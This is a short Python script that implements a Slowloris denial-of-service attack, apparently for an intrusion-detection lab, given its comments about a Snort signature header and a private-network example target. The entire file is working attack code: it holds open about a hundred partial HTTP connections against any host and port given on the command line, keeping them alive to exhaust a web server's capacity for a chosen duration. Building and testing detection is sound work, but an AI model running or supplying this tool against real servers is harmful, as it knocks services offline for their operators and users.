#!/usr/bin/env python3
"""
Slowloris DoS Attack Simulation
For educational and testing purposes only.
"""

import socket
import random
import time
import sys

def create_socket(target, port):
    """Create a socket and send initial HTTP headers"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(4)
        s.connect((target, port))

        # Send partial HTTP request
        request = f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n"
        s.send(request.encode())
        s.send(f"Host: {target}\r\n".encode())
        s.send("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n".encode())
        s.send("Accept-language: en-US,en,q=0.5\r\n".encode())
        s.send("Connection: keep-alive\r\n".encode())
        # Signature header for Snort detection
        s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())

        return s
    except Exception as e:
        return None

def slowloris(target, port, duration):
    """Execute Slowloris attack for specified duration"""

    print(f"[*] Starting Slowloris attack")
    print(f"[*] Target: {target}:{port}")
    print(f"[*] Duration: {duration} seconds")
    print("")

    sockets = []
    start_time = time.time()

    # Initial socket creation
    print("[*] Creating initial sockets...")
    for _ in range(100):
        s = create_socket(target, port)
        if s:
            sockets.append(s)

    print(f"[*] Initial sockets created: {len(sockets)}")

    while time.time() - start_time < duration:
        # Maintain socket count
        while len(sockets) < 100:
            s = create_socket(target, port)
            if s:
                sockets.append(s)

        # Keep sockets alive
        print(f"[*] Active connections: {len(sockets)}")

        for s in list(sockets):
            try:
                # Send keep-alive header (Snort detection signature)
                s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
            except Exception:
                sockets.remove(s)

        time.sleep(1)

    # Cleanup
    print("[*] Cleaning up connections...")
    for s in sockets:
        try:
            s.close()
        except:
            pass

    print(f"[+] Slowloris attack completed after {duration} seconds")

def main():
    if len(sys.argv) != 4:
        print(f"Usage: {sys.argv[0]} <target> <port> <duration>")
        print(f"Example: {sys.argv[0]} 172.20.0.20 80 30")
        sys.exit(1)

    target = sys.argv[1]
    port = int(sys.argv[2])
    duration = int(sys.argv[3])

    try:
        slowloris(target, port, duration)
    except KeyboardInterrupt:
        print("\n[!] Attack interrupted by user")
        sys.exit(0)

if __name__ == "__main__":
    main()
